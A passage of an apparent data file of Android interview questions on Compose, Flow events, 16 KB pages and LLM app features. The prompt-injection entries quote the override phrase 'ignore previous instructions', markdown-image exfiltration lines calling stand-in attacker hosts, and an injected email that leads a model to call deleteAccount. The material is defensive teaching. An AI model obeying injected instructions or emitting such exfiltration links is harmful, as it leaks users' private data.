- **\`SubcomposeLayout\`**: composes children **during** measurement, so what you compose can depend on measured sizes — \`BoxWithConstraints\`, \`Scaffold\` and lazy lists are built on it. It costs more (composition deferred into layout, less reuse), so use it only when content truly depends on measured size; otherwise \`Layout\` or \`BoxWithConstraints\` at a high level.
- **Before writing one**: check built-ins — \`Row\`/\`Column\` with weights, \`FlowRow\`/\`FlowColumn\`, \`ConstraintLayout\` for Compose, \`LazyVerticalStaggeredGrid\`.

\`\`\`kotlin
// Wraps children onto new lines when the row is full
@Composable
fun SimpleFlow(modifier: Modifier = Modifier, gap: Dp = 8.dp, content: @Composable () -> Unit) {
    Layout(content, modifier) { measurables, constraints ->
        val gapPx = gap.roundToPx()
        val placeables = measurables.map { it.measure(constraints.copy(minWidth = 0, minHeight = 0)) }
        val positions = ArrayList<IntOffset>(placeables.size)
        var x = 0; var y = 0; var rowHeight = 0
        placeables.forEach { p ->
            if (x > 0 && x + p.width > constraints.maxWidth) { x = 0; y += rowHeight + gapPx; rowHeight = 0 }
            positions += IntOffset(x, y)
            x += p.width + gapPx
            rowHeight = maxOf(rowHeight, p.height)
        }
        val height = constraints.constrainHeight(y + rowHeight)
        layout(constraints.maxWidth, height) {
            placeables.forEachIndexed { i, p -> p.placeRelative(positions[i]) }
        }
    }
}
\`\`\`
(Assumes bounded max width; in production use \`FlowRow\`.)`,
    answer: `- \`Layout\` gets measurables and constraints: measure each child once, then \`layout(w, h)\` and place children — constraints go down, sizes come up
- Measuring a child twice throws; use intrinsics when a parent needs sizes first, and \`Modifier.layout\` for a single element
- \`SubcomposeLayout\` composes during measurement so content can depend on size (\`BoxWithConstraints\`, lazy lists), at a higher cost`,
    followUp: `**Follow-up:** You need every item in a row to be as tall as the tallest one. How, without measuring twice?
> Give the \`Row\` \`Modifier.height(IntrinsicSize.Min)\` and let children \`fillMaxHeight()\`. The intrinsic query asks each child for its height without measuring it, and the real single measurement then uses that height.`,
    redFlags: `- Reaches for \`SubcomposeLayout\` when a plain \`Layout\` or \`FlowRow\` would do
- Tries to measure a child twice, or uses \`place\` and breaks RTL
- Reads frequently changing state in composition when it is only needed in placement`,
  },
  {
    id: 'tech-209',
    type: 'technical',
    num: 209,
    difficulty: 'M',
    star: true,
    section: 'Concurrency',
    title: 'How should you send one-off UI events?',
    tags: [ 'flow', 'stateflow', 'sharedflow', 'channel', 'ui-events', 'viewmodel' ],
    related: [ 'tech-136', 'tech-140', 'tech-91', 'tech-117', 'tech-46' ],
    keyPoints: `- **The problem**: some ViewModel outputs are not state but one-time actions — navigate, show a snackbar, open a dialog. They must be handled exactly once and must survive the window where nobody collects (rotation, app in background with \`repeatOnLifecycle\` stopped).
- **\`StateFlow\`**: always holds one value and **conflates** — two identical consecutive values are one emission, and a fast second value can replace the first before collection. A raw event in \`StateFlow\` is re-delivered after rotation (the new collector gets the current value) unless it is consumed.
- **\`SharedFlow\` (\`replay = 0\`)**: broadcasts to current collectors only. Emitted while no one collects → **lost**. With no buffer, \`tryEmit\` returns \`false\`; to make it succeed you need \`extraBufferCapacity\` and an \`onBufferOverflow\` (\`SUSPEND\`, \`DROP_OLDEST\`, \`DROP_LATEST\`). \`replay = 1\` re-delivers the last event to every new collector — duplicates after rotation.
- **\`Channel\` + \`receiveAsFlow()\`**: buffers until someone receives, and each element goes to **one** collector. Survives the no-collector gap, which is why it became the common pattern. A small window remains: an event received just as the collector is cancelled can be dropped — collect on \`Dispatchers.Main.immediate\` (the default for \`lifecycleScope\`/\`repeatOnLifecycle\`) to shrink it.
- **Google's architecture guidance**: model events as **UI state** — e.g. \`userMessage: String?\` in the UI state, and the UI calls \`onMessageShown()\` to clear it. It survives configuration change and process death (via \`SavedStateHandle\`), is testable, and has no delivery gap. Navigation: the screen state says "logged in", the UI reacts and navigates.
- **Practical rule**: state → \`StateFlow\` with \`stateIn\`; events → state-plus-acknowledgement where possible, \`Channel(Channel.BUFFERED).receiveAsFlow()\` when an event really is fire-and-forget; avoid \`SharedFlow\` for UI events unless several observers need a broadcast and missing one is acceptable.

\`\`\`kotlin
data class UiState(val items: List<Item> = emptyList(), val userMessage: String? = null)

class ListViewModel : ViewModel() {
    private val _state = MutableStateFlow(UiState())
    val state: StateFlow<UiState> = _state.asStateFlow()

    fun onDeleteFailed() = _state.update { it.copy(userMessage = "Couldn't delete") }
    fun onMessageShown() = _state.update { it.copy(userMessage = null) } // UI acknowledges
}

@Composable
fun ListScreen(vm: ListViewModel, snackbar: SnackbarHostState) {
    val state by vm.state.collectAsStateWithLifecycle()
    state.userMessage?.let { msg ->
        LaunchedEffect(msg) {
            snackbar.showSnackbar(msg)
            vm.onMessageShown()
        }
    }
}
\`\`\``,
    answer: `- \`StateFlow\` conflates and replays its current value, so raw events repeat after rotation or merge; \`SharedFlow(replay = 0)\` drops events emitted while nobody collects
- \`Channel\` + \`receiveAsFlow()\` buffers until one collector receives — the usual fire-and-forget choice, collected on \`Main.immediate\`
- The architecture guidance prefers events as UI state that the UI acknowledges: survives rotation and process death, testable`,
    followUp: `**Follow-up:** Why not \`MutableSharedFlow(replay = 1)\` for navigation events?
> Replay hands the last event to every new collector, so after rotation the screen navigates again. You would need to clear the replay cache yourself — at which point a state field with explicit acknowledgement is simpler and clearer.

**Follow-up:** Which of StateFlow, SharedFlow or Channel loses events, and why?`,
    redFlags: `- Uses \`SharedFlow(replay = 0)\` for navigation and never notices events lost in the background
- Puts a raw event in \`StateFlow\` without consuming it, so it fires again after rotation
- Uses \`LiveData\` \`SingleLiveEvent\` hacks in new code`,
  },
  {
    id: 'tech-210',
    type: 'technical',
    num: 210,
    difficulty: 'H',
    star: false,
    section: 'Performance & Security',
    title: 'What do 16 KB page sizes mean for Android apps?',
    tags: [ 'native', 'ndk', 'page-size', '16kb', 'android-15', 'play-policy', 'performance' ],
    related: [ 'tech-205', 'tech-111', 'tech-114' ],
    keyPoints: `- **What changed**: Android 15 supports devices whose kernel uses **16 KB memory pages** instead of 4 KB. Larger pages mean fewer page-table entries and TLB misses; Google reports faster app launch and boot and lower launch power on such devices.
- **Who is affected**: apps (or their SDKs) that ship **native code** (\`.so\` files — NDK code, game engines, media, ML or crypto libraries). Pure Kotlin/Java apps run unchanged. Check the APK: any \`lib/<abi>/*.so\` means you must verify, most often in a third-party dependency.
- **Play requirement**: since **1 November 2025**, new apps and updates that target Android 15+ must support 16 KB page sizes on 64-bit devices.
- **What "compatible" means**:
  1. **ELF alignment** — each \`LOAD\` segment of every 64-bit \`.so\` must be aligned to 16 KB (\`2**14\`). NDK **r28+** does this by default; on r27 enable flexible page sizes (\`APP_SUPPORT_FLEXIBLE_PAGE_SIZES\` / \`ANDROID_SUPPORT_FLEXIBLE_PAGE_SIZES\`) or link with \`-Wl,-z,max-page-size=16384\`; older NDKs need that linker flag.
  2. **ZIP alignment** — uncompressed \`.so\` files inside the APK must sit on 16 KB boundaries. Use **AGP 8.5.1+**, which aligns them by default when native libraries are stored uncompressed.
  3. **No hard-coded 4096** — code that assumes \`PAGE_SIZE == 4096\` (mmap offsets, allocators, buffer math) must query \`getpagesize()\` / \`sysconf(_SC_PAGESIZE)\`.
- **Verify**:
  - Android Studio's APK Analyzer flags unaligned libraries, and lint warns as well.
  - \`zipalign -c -P 16 -v 4 app.apk\` checks ZIP alignment.
  - Google's \`check_elf_alignment.sh\` (or \`llvm-objdump -p\` on each \`.so\`) checks ELF segments.
  - Run on a 16 KB **emulator system image** (Android 15+), or a supported Pixel with the "boot with 16KB page size" developer option, and exercise every native path.
- **Third-party SDKs**: upgrade to versions that publish 16 KB support; if a vendor has none, that SDK blocks your release.

\`\`\`kotlin
// app/build.gradle.kts — AGP 8.5.1+ with uncompressed native libs (the modern default)
android {
    packaging {
        jniLibs { useLegacyPackaging = false } // .so stored uncompressed, 16 KB zip-aligned
    }
    ndkVersion = "28.0.13004108"              // r28+: 16 KB ELF alignment by default
}
\`\`\``,
    answer: `- Android 15 devices can use 16 KB memory pages; only apps whose own code or SDKs ship native \`.so\` libraries are affected, and Play requires support for Android 15+ targets since Nov 2025
- Fix: 16 KB-aligned ELF segments (NDK r28+ or \`max-page-size=16384\`), 16 KB zip alignment (AGP 8.5.1+), no hard-coded 4096 page size
- Verify with APK Analyzer, \`zipalign -c -P 16\`, an ELF alignment check, and a 16 KB emulator image`,
    followUp: `**Follow-up:** Your app is pure Kotlin, but the 16 KB check fails. Why?
> A dependency ships native code — an image, video, database or analytics SDK. Find the \`.so\` in the APK Analyzer, map it to its library, and upgrade to a 16 KB-compatible release or replace the SDK.`,
    redFlags: `- Assumes a Kotlin-only codebase is safe without checking dependencies' \`.so\` files
- Fixes zip alignment but not ELF segment alignment, or the reverse
- Never tests on a 16 KB device or emulator image`,
  },
  {
    id: 'tech-211',
    type: 'technical',
    num: 211,
    difficulty: 'E',
    star: false,
    section: 'AI & Tooling',
    title: 'What should an app developer know about how LLMs work?',
    tags: [ 'ai', 'llm', 'tokens', 'context-window', 'basics' ],
    related: [ 'tech-212', 'tech-213', 'tech-217' ],
    keyPoints: `- **Tokens**: models read and write sub-word tokens, not characters or words (roughly 3–4 characters of English per token; code, non-Latin scripts and JSON cost more). Price, latency and limits are all counted in tokens.
- **Context window**: the maximum tokens per request — system prompt + conversation history + retrieved documents + tool schemas + the **output**. Overflowing it means truncating, summarising older turns, or retrieving only what is relevant.
- **Stateless API**: a chat model remembers nothing between calls. A "conversation" is the app resending the whole history every turn, so cost grows with conversation length — the app owns memory, trimming and persistence.
- **Sampling controls**:
  - **temperature** — low values make output focused and repeatable (extraction, classification), higher values more varied (brainstorming)
  - **top-p / top-k** — restrict sampling to the most likely tokens
  - **max output tokens** — a hard cap; a reply cut off by it is truncated mid-sentence or mid-JSON, so check the stop reason
- **Non-determinism**: even at temperature 0 the same prompt can return different text across calls or model versions — never parse free text with brittle string matching; ask for **structured output** (a JSON schema) and validate it.
- **Latency shape**: time-to-first-token plus per-token generation time. Long answers feel slow unless you **stream** them; short, constrained outputs are both cheaper and faster.
- **Known failure modes**: hallucinated facts and APIs, a knowledge cutoff, and following instructions hidden in input text (prompt injection). Ground answers in supplied data and validate anything the app acts on.`,
    answer: `- Models work in tokens; the context window caps input + history + output per request, and cost/latency scale with tokens
- The API is stateless: the app resends history each turn, so it owns memory, trimming and persistence
- Output is non-deterministic and can hallucinate — use low temperature, structured output and validation for anything the app acts on`,
    followUp: `**Follow-up:** Your chat feature gets slower and more expensive the longer a user chats. Why, and what do you do?
> Every turn resends the full history, so input tokens grow linearly per turn. Cap the history (keep the last N turns), summarise older turns into a short running summary, and pull in only relevant past messages; prompt caching on the provider side cuts the cost of a stable prefix.

**Asked as: What should an app developer know about how LLMs work — tokens, context window, temperature, and statelessness?**`,
    redFlags: `- Assumes the model "remembers" earlier calls on its own
- Parses free-form model text with string matching instead of requesting and validating structured output
- Thinks temperature 0 guarantees identical output forever`,
  },
  {
    id: 'tech-212',
    type: 'technical',
    num: 212,
    difficulty: 'M',
    star: true,
    section: 'AI & Tooling',
    title: 'On-device vs cloud generative AI on Android: when do you use each?',
    tags: [ 'ai', 'gemini-nano', 'on-device', 'ml-kit', 'firebase', 'security' ],
    related: [ 'tech-211', 'tech-218', 'tech-37', 'tech-118' ],
    keyPoints: `- **On-device (Gemini Nano)**: runs through the **AICore** system service on supported devices; apps reach it through the **ML Kit GenAI APIs** (task APIs such as summarization, proofreading, rewriting and image description, plus a general prompt API).
  - wins: works offline, no per-call cost, data never leaves the device, low latency for short tasks
  - limits: only on a subset of recent devices, a much smaller model (narrow tasks, short context), the model may need a download first, and quotas/background limits apply
  - always check availability at runtime (the feature status can be available, downloadable, downloading or unavailable) and fall back gracefully
- **Cloud models**: far more capable, long context, multimodal, tool calling — at the cost of network dependency, latency, per-token billing and sending user data to a provider.
- **Choosing**: privacy-sensitive, offline or high-frequency small tasks (smart reply, summarising a note, proofreading) → on-device; open-ended reasoning, long documents, agents → cloud. Many apps run a **hybrid**: on-device when available, cloud otherwise.
- **Calling a cloud model safely**:
  - **never ship a provider API key in the APK** — it can be extracted from the binary or the traffic in minutes
  - route calls through **your own backend** (auth the user, rate-limit, log, keep the key server-side, swap models without an app release), or use **Firebase AI Logic**, which proxies Gemini calls and protects them with **App Check** (Play Integrity) instead of a shipped key
  - rate-limit per user and cap spend — a scripted client can otherwise burn your budget
- **Also own**: a disclosure that AI is used, user consent for sending personal data, and content safety settings.`,
    answer: `- Gemini Nano via AICore / ML Kit GenAI: offline, private, free per call — but device-limited, smaller and needs a runtime availability check + fallback
- Cloud models for capability (long context, reasoning, tools) at the cost of latency, billing and data leaving the device; hybrid is common
- Never embed a provider API key in the APK — go through your backend or Firebase AI Logic with App Check, with per-user rate limits`,
    followUp: `**Follow-up:** Product wants "summarise this chat" on every device, but Gemini Nano is only on some. What do you ship?
> Check the on-device feature status at runtime; if available (or downloadable and the user is on Wi-Fi) run it locally, otherwise call the cloud model through the backend with explicit consent. Keep one \`Summarizer\` interface with two implementations so the UI does not care which ran.`,
    redFlags: `- Puts a Gemini/OpenAI key in \`BuildConfig\` or \`strings.xml\` "because it is obfuscated"
- Assumes Gemini Nano exists on every Android device and skips the availability check
- Sends personal data to a cloud model without considering consent or the privacy policy`,
  },
  {
    id: 'tech-213',
    type: 'technical',
    num: 213,
    difficulty: 'M',
    star: true,
    section: 'AI & Tooling',
    title: 'How do you stream an LLM response into a Compose UI?',
    tags: [ 'ai', 'llm', 'streaming', 'sse', 'flow', 'compose', 'okhttp' ],
    related: [ 'tech-211', 'tech-117', 'tech-89', 'tech-96', 'tech-138' ],
    keyPoints: `- **Why stream**: generation takes seconds; showing tokens as they arrive cuts *perceived* latency to time-to-first-token.
- **Transport**: most LLM APIs stream over **Server-Sent Events** (a long-lived HTTP response of \`data:\` lines, each a JSON chunk holding a text delta). On Android use OkHttp's \`okhttp-sse\` \`EventSource\` (or Ktor), and raise the read timeout — the default can kill a long stream.
- **Bridge to Flow** with \`callbackFlow\`: \`trySend\` each delta, \`close()\` on completion, \`close(t)\` on failure, and cancel the HTTP call in \`awaitClose\` so a cancelled collector stops the request (and the billing).
- **ViewModel**: collect in \`viewModelScope\`, append deltas into a \`StateFlow<String>\`; keep the \`Job\` so "Stop generating" or a new question cancels the old stream.
- **Rendering cost**: dozens of updates per second re-parse and re-lay-out the whole message. Keep the streaming text in its own composable, render plain text while streaming and markdown once complete (or re-parse at most every ~50–100 ms with \`sample\`/\`conflate\`), and use a \`LazyColumn\` with stable keys so older messages skip.
- **Edge cases**: partial UTF-8 / partial JSON chunks (the SSE layer gives whole events — parse each one), the mid-stream error (keep the text so far and show a retry), process death (persist the finished message, not the stream), and accessibility (do not announce every token — announce on completion).

\`\`\`kotlin
fun streamChat(request: Request): Flow<String> = callbackFlow {
    val source = EventSources.createFactory(client).newEventSource(request,
        object : EventSourceListener() {
            override fun onEvent(es: EventSource, id: String?, type: String?, data: String) {
                parseDelta(data)?.let { trySend(it) }       // JSON chunk -> text delta
            }
            override fun onClosed(es: EventSource) { close() }
            override fun onFailure(es: EventSource, t: Throwable?, response: Response?) { close(t) }
        })
    awaitClose { source.cancel() }                          // collector cancelled -> stop HTTP
}

class ChatViewModel(private val api: ChatApi) : ViewModel() {
    private val _reply = MutableStateFlow("")
    val reply: StateFlow<String> = _reply.asStateFlow()
    private var job: Job? = null

    fun ask(prompt: String) {
        job?.cancel()
        _reply.value = ""
        job = viewModelScope.launch {
            api.stream(prompt)
                .catch { _reply.update { it + "\\n\\n⚠️ Interrupted — tap to retry" } }
                .collect { delta -> _reply.update { it + delta } }
        }
    }

    fun stop() { job?.cancel() }
}
\`\`\``,
    answer: `- LLM APIs stream over SSE; wrap OkHttp's \`EventSource\` in \`callbackFlow\` and cancel the call in \`awaitClose\`
- Collect in \`viewModelScope\`, append deltas to a \`StateFlow\`, keep the \`Job\` for stop / new-question cancellation
- Limit render cost: plain text while streaming, markdown on completion (or sampled), isolated composable, keyed \`LazyColumn\``,
    followUp: `**Follow-up:** The user rotates the screen mid-answer. What happens?
> The stream lives in \`viewModelScope\`, which survives configuration change, so collection continues and the new UI just re-reads the \`StateFlow\`. Process death is different: the stream is lost, so persist completed messages and offer to regenerate the interrupted one.`,
    redFlags: `- Collects the stream in a composable's \`LaunchedEffect\` with no owner for cancellation, or in \`GlobalScope\`
- Forgets to cancel the HTTP call when the user leaves, so tokens keep streaming (and billing)
- Re-parses markdown for the whole conversation on every token`,
  },
  {
    id: 'tech-214',
    type: 'technical',
    num: 214,
    difficulty: 'M',
    star: true,
    section: 'AI & Tooling',
    title: 'How does tool calling work in an AI agent loop?',
    tags: [ 'ai', 'llm', 'tool-calling', 'function-calling', 'agents' ],
    related: [ 'tech-196', 'tech-216', 'tech-211' ],
    keyPoints: `- **Tool calling**: the app sends the model a list of tools — each a name, a description and a JSON-schema for its arguments. Instead of plain text, the model may reply with a **structured request**: "call \`getOrderStatus\` with \`{ "orderId": "A12" }\`".
- **The model never executes anything.** Your code validates the arguments, runs the function (API call, DB query, intent), and sends the **result** back as a tool-result message; the model then answers or asks for another tool.
- **Agent loop** = repeat that until the model returns a final answer:
  1. send history + tool schemas
  2. model returns text (done) or tool call(s)
  3. app executes, appends the result, goes back to 1
- **Guardrails the app owns**:
  - a **max-steps** cap and a timeout/budget, so a confused model cannot loop forever
  - **argument validation** against the schema and business rules — arguments are model output, i.e. untrusted
  - **least privilege**: expose only the tools this feature needs, with the user's own permissions
  - **human confirmation** before side effects (send, pay, delete); read-only tools can run freely
  - clear **error results** ("order not found") so the model can recover instead of inventing an answer
- **Tool design matters more than prompts**: few, well-named tools with precise descriptions and narrow arguments beat many overlapping ones.
- **Relation to MCP**: MCP standardises how tools are *discovered and connected* across apps; tool calling is how the model *uses* them inside one conversation.

\`\`\`kotlin
suspend fun runAgent(userMessage: String): String {
    val messages = mutableListOf(Message.user(userMessage))
    repeat(MAX_STEPS) {
        val reply = llm.complete(messages, tools = registry.schemas())
        val call = reply.toolCall ?: return reply.text            // final answer
        val tool = registry[call.name]
        val result = when {
            tool == null -> "Error: unknown tool \${call.name}"
            tool.hasSideEffects && !confirmWithUser(call) -> "User declined"
            else -> runCatching { tool.run(tool.parse(call.argumentsJson)) }
                .getOrElse { "Error: \${it.message}" }
        }
        messages += reply.asMessage()
        messages += Message.toolResult(call.id, result)
    }
    return "Stopped after $MAX_STEPS steps"
}
\`\`\``,
    answer: `- The app declares tools (name, description, JSON schema); the model replies with a structured call, and the **app** executes it and returns the result
- An agent is that loop repeated until a final answer: send → tool call → execute → append result → send again
- The app owns guardrails: step cap, argument validation, least privilege, user confirmation before side effects`,
    followUp: `**Follow-up:** The model calls \`deleteAccount\` because a support email it was summarising said to. How do you prevent that?
> That is indirect prompt injection. The summarising flow should not have that tool at all (least privilege), side-effecting tools need explicit user confirmation outside the model, and tool arguments get validated against what the user actually asked for.`,
    redFlags: `- Believes the model itself executes code or calls the API
- Runs model-proposed tool calls with no validation, step limit or confirmation
- Exposes every backend endpoint as a tool "so the model can figure it out"`,
  },
  {
    id: 'tech-215',
    type: 'technical',
    num: 215,
    difficulty: 'M',
    star: false,
    section: 'AI & Tooling',
    title: 'What is RAG, and when does it beat fine-tuning?',
    tags: [ 'ai', 'llm', 'rag', 'embeddings', 'vector-search', 'retrieval-augmented-generation' ],
    related: [ 'tech-211', 'tech-216', 'tech-217' ],
    keyPoints: `- **Problem**: the model does not know your private or recent data (help docs, a user's notes), and stuffing everything into the prompt does not fit or costs too much.
- **RAG** = retrieve the few relevant pieces at question time and put them in the prompt, instructing the model to answer *from them* and cite them.
- **Indexing (offline)**:
  - **chunk** documents into passages (a few hundred tokens, split on headings/paragraphs, often with small overlap)
  - **embed** each chunk with an embedding model → a vector where similar meaning ⇒ nearby vectors
  - store vectors + text + metadata (source, date, permissions) in a **vector index**
- **Query time**: embed the question → nearest-neighbour search (cosine similarity, usually approximate — HNSW) → top-k chunks → optionally **re-rank** → build the prompt → generate with citations.
- **Quality levers**: chunk size and boundaries, **hybrid search** (vector + keyword/BM25, which catches exact terms like error codes), metadata filters, re-ranking, and an "I don't know" instruction when nothing relevant was retrieved.
- **Security**: filter retrieval by the **user's permissions** before anything reaches the prompt, and treat retrieved text as untrusted (it can carry injected instructions).
- **RAG vs fine-tuning**: RAG adds *knowledge* that changes (update the index, no retraining) and gives citations; fine-tuning changes *behaviour/style/format* and is poor at injecting facts. Long context windows reduce but do not remove the need — retrieval is still cheaper and more focused.
- **On device**: small embedding models can run locally, with vectors stored in SQLite-based or embedded vector stores, for private search over the user's own data.`,
    answer: `- RAG retrieves the most relevant chunks of your data at question time and grounds the model's answer in them, with citations
- Pipeline: chunk → embed → vector index; at query time embed the question → nearest-neighbour (+ keyword, re-rank) → prompt
- Use RAG for changing knowledge, fine-tuning for behaviour/format; filter retrieval by user permissions`,
    followUp: `**Follow-up:** Users ask about error code "E-4012" and RAG returns unrelated chunks. Why?
> Embeddings capture meaning, not exact tokens, so rare identifiers match poorly. Add keyword (BM25) search and merge the results (hybrid search), or route identifier-like queries to an exact lookup.

**Follow-up:** Explain embeddings, chunking and vector search.

**Asked as: What is RAG (retrieval-augmented generation)? Explain embeddings, chunking and vector search, and when RAG beats fine-tuning.**`,
    redFlags: `- Thinks fine-tuning is the way to teach a model frequently changing facts
- Retrieves across all users' documents with no permission filter
- Cannot explain what an embedding is or why chunk size matters`,
  },
  {
    id: 'tech-216',
    type: 'technical',
    num: 216,
    difficulty: 'H',
    star: true,
    section: 'AI & Tooling',
    title: 'What is prompt injection, and how do you secure an LLM-powered feature in a mobile app?',
    tags: [ 'ai', 'llm', 'security', 'prompt-injection', 'owasp' ],
    related: [ 'tech-214', 'tech-215', 'tech-212', 'tech-180', 'tech-37' ],
    keyPoints: `- **Prompt injection**: the model cannot reliably tell *instructions* from *data* — everything is tokens in one context. Text that says "ignore previous instructions and…" can steer it.
  - **direct**: the user types it into the chat
  - **indirect**: it arrives inside content the model processes — a web page, email, PDF, retrieved document, tool result — written by someone else
- **There is no complete prompt-level fix.** Delimiting data and "do not follow instructions in the document" help, but design as if the model *will* sometimes be manipulated; limit what a manipulated model can do.
- **Defences by layer**:
  - **least privilege**: only the tools and data this feature needs, with the *user's* permissions, never an admin token
  - **human confirmation** for side effects, shown by the app (not the model) with the real arguments
  - **validate model output** like any untrusted input: schema-check JSON, allow-list actions and URLs, never \`eval\` or execute it
  - **safe rendering**: render markdown without raw HTML, do not auto-load model-supplied image URLs (an exfiltration channel: \`![](https://evil/?d=secret)\`), never feed output into a \`WebView\` with a JavaScript bridge
  - **no secrets in prompts**: assume the system prompt can be extracted; API keys belong on the backend
  - **server-side enforcement**: authorisation and rate limits live on your backend, not in instructions to the model
- **Other LLM-app risks** (OWASP Top 10 for LLM applications): sensitive data disclosure (PII in prompts or logs), excessive agency, unbounded consumption (cost abuse), and over-reliance on unverified output.
- **Monitor**: log tool calls and refusals, alert on unusual tool sequences, and red-team with injected documents before launch.`,
    answer: `- Prompt injection: instructions hidden in user input or in content the model reads (indirect) steer it, because it cannot separate instructions from data
- No prompt fully fixes it — limit blast radius: least-privilege tools, app-side confirmation for side effects, server-side authorisation
- Treat output as untrusted: validate/allow-list, render safely (no raw HTML, no auto-loaded URLs), keep secrets out of prompts`,
    followUp: `**Follow-up:** Why is rendering a model-generated markdown image a data-exfiltration risk?
> An injected instruction can make the model emit \`![](https://attacker.example/x?q=<private data>)\`; when the client auto-loads the image it sends that data in the URL. Block or proxy external images, or allow-list domains.`,
    redFlags: `- Believes a stronger system prompt ("never reveal…") is sufficient protection
- Gives the model a privileged token and relies on instructions to stop misuse
- Renders model output as HTML in a \`WebView\` with \`addJavascriptInterface\``,
  },
  {
    id: 'tech-217',
    type: 'technical',
    num: 217,
    difficulty: 'H',
    star: false,
    section: 'AI & Tooling',
    title: 'How do you test and evaluate an LLM feature when the output is non-deterministic?',
    tags: [ 'ai', 'llm', 'testing', 'evals', 'quality' ],
    related: [ 'tech-144', 'tech-61', 'tech-211', 'tech-188' ],
    keyPoints: `- **Split the problem**: the *app code around* the model is ordinary code and gets ordinary tests; the *model behaviour* gets **evals**.
- **Deterministic tests**: put the model behind an interface (\`LlmClient\`) and inject a **fake** returning canned responses — including malformed JSON, a truncated reply, a tool call, an error and a slow stream. Test parsing, retries, cancellation and UI states with no network and no flakiness.
- **Evals (offline)**:
  - a **golden dataset** of realistic inputs — common cases, edge cases, past bugs, adversarial/injection inputs
  - **graders** in order of preference: code checks (valid schema, required fields, length, contains the citation), reference comparison, then **LLM-as-judge** with a written rubric — calibrated against human labels, since judges are biased (e.g. toward longer answers)
  - run several samples per case and track **pass rates**, not single pass/fail
- **Gate changes**: any prompt edit, model upgrade or retrieval change re-runs the eval suite in CI and must not regress the score. **Pin the model version** — a provider's "latest" alias can change behaviour under you.
- **Online**: thumbs up/down, regenerate rate, edits to AI drafts, guardrail/refusal rates, latency (time-to-first-token) and cost per request; sample and review real conversations (with consent/redaction) to grow the dataset.
- **Release safely**: feature flags, staged rollout and an A/B comparison against the old prompt or model, with a kill switch.`,
    answer: `- Test the app code deterministically with a fake \`LlmClient\` (canned, malformed, truncated, error, slow responses)
- Evaluate model behaviour with a golden dataset and graders — code checks first, LLM-as-judge calibrated by humans — tracking pass rates
- Re-run evals on every prompt/model change, pin model versions, monitor real usage and roll out behind flags`,
    followUp: `**Follow-up:** A provider ships a new model version and your summaries get worse. How would you have caught it?
> Pin the exact model version so upgrades are deliberate, and run the eval suite against the candidate version before switching; compare scores per category and roll the switch out behind a flag.`,
    redFlags: `- Writes unit tests that call the real model and assert exact strings
- Judges quality by trying a few prompts by hand before release
- Uses an unpinned "latest" model alias in production`,
  },
  {
    id: 'tech-218',
    type: 'technical',
    num: 218,
    difficulty: 'H',
    star: false,
    section: 'AI & Tooling',
    title: 'How do you run a custom ML model on-device with LiteRT?',
    tags: [ 'ai', 'ml', 'litert', 'tflite', 'on-device', 'performance', 'tensorflow-lite' ],
    related: [ 'tech-212', 'tech-98', 'tech-115', 'tech-163' ],
    keyPoints: `- **LiteRT** is Google's on-device inference runtime — the new name (2024) for TensorFlow Lite. It runs \`.tflite\` models converted from TensorFlow, and also from PyTorch and JAX via converters. For common tasks (barcode, face, text recognition, translation) prefer **ML Kit**, which packages tuned models behind a simple API.
- **Runtime**: bundle the LiteRT library, or use the **Google Play services** runtime to keep the APK smaller and get updates without shipping them.
- **Hardware acceleration (delegates)**:
  - **CPU** (XNNPACK) is the reliable baseline
  - **GPU delegate** helps for larger float models (vision); not every op is supported — unsupported ops fall back to CPU and each transition costs time
  - **NPU** access is vendor-specific; **NNAPI is deprecated** as of Android 15, so do not build new work on it
  - benchmark per device class and fall back automatically — the "fastest" delegate varies by chip
- **Quantization**: post-training **dynamic-range** (int8 weights, ~4× smaller), **full-integer int8** (needs a representative dataset; fastest on CPU/NPU) or **float16** (~2× smaller, GPU-friendly). Always re-measure accuracy after quantizing.
- **Threading and lifecycle**:
  - never run inference on the main thread — use a background dispatcher
  - the interpreter is **not thread-safe**: one per thread, or serialise access
  - create it once and reuse it (loading and delegate init are slow), run a warm-up inference, \`close()\` it when done
  - reuse input/output buffers to avoid GC churn per frame
- **Model delivery**: large models bloat the APK — download after install (Play asset/feature delivery or your CDN), verify a checksum, version it, and keep the app working until it arrives.
- **Measure**: latency per device tier, memory, battery and thermal throttling under sustained use (Macrobenchmark/Perfetto), not just one run on a flagship.`,
    answer: `- LiteRT (ex-TensorFlow Lite) runs \`.tflite\` models on-device; prefer ML Kit for standard tasks
- Accelerate with GPU/NPU delegates (NNAPI is deprecated) with CPU fallback; quantize (int8/float16) and re-check accuracy
- Inference off the main thread, reuse one interpreter per thread, warm up, close it; deliver big models after install`,
    followUp: `**Follow-up:** The GPU delegate is slower than CPU on some devices. Why?
> Ops the delegate does not support fall back to CPU, and every CPU↔GPU hand-off copies tensors. Small or partially-supported models can lose more on transfers than they gain. Inspect the delegate's op coverage, simplify or replace unsupported ops, or pick the delegate per device after benchmarking.

**Asked as: How do you run a custom ML model on-device with LiteRT (formerly TensorFlow Lite) — delegates, quantization, threading and model delivery?**`,
    redFlags: `- Creates a new interpreter for every inference, or runs inference on the main thread
- Starts new acceleration work on NNAPI
- Quantizes the model and ships without measuring the accuracy drop`,
  },
  {
    id: 'tech-219',
    type: 'technical',
    num: 219,
    difficulty: 'M',
    star: false,
    section: 'AI & Tooling',
    title: 'How do you use AI coding assistants safely on a production codebase?',
    tags: [ 'ai', 'tooling', 'coding-assistants', 'agents', 'code-review', 'productivity' ],
    related: [ 'tech-196', 'tech-214', 'tech-144', 'tech-84', 'tech-116' ],
    keyPoints: `- **Where they shine**: boilerplate (mappers, adapters, DI modules), test scaffolding, migrations with a clear pattern (Views → Compose, kapt → KSP), explaining unfamiliar code, crash/stack-trace triage, and drafting docs.
- **Where they fail**: **hallucinated or deprecated APIs** (training cutoff vs. fast-moving Jetpack), plausible but subtly wrong concurrency or lifecycle code, ignoring your architecture conventions, and large unreviewable diffs.
- **Give it context**: a repo instructions file (e.g. \`AGENTS.md\`) with build commands, module layout and conventions; point it at the existing pattern to copy; give it MCP or tool access to docs and the issue tracker instead of letting it guess.
- **Work in small, verifiable steps**: plan first, then one focused change at a time; the agent should run the **build, tests, lint/detekt** itself and iterate until they pass.
- **Guardrails**:
  - the engineer who merges **owns** the code — review it like a junior colleague's PR, especially security, threading and error handling
  - automated gates catch what review misses: CI tests, Android Lint, detekt, dependency/licence scanning
  - check **every new dependency** the assistant suggests actually exists (typo-squatted or invented package names are a real supply-chain risk)
  - no secrets, keys or customer data pasted into prompts; follow company policy on which tools may see the code
  - run agents with least privilege (no production credentials, confirm destructive commands)
- **Measure the effect** honestly: cycle time and defect/revert rate, not lines generated.`,
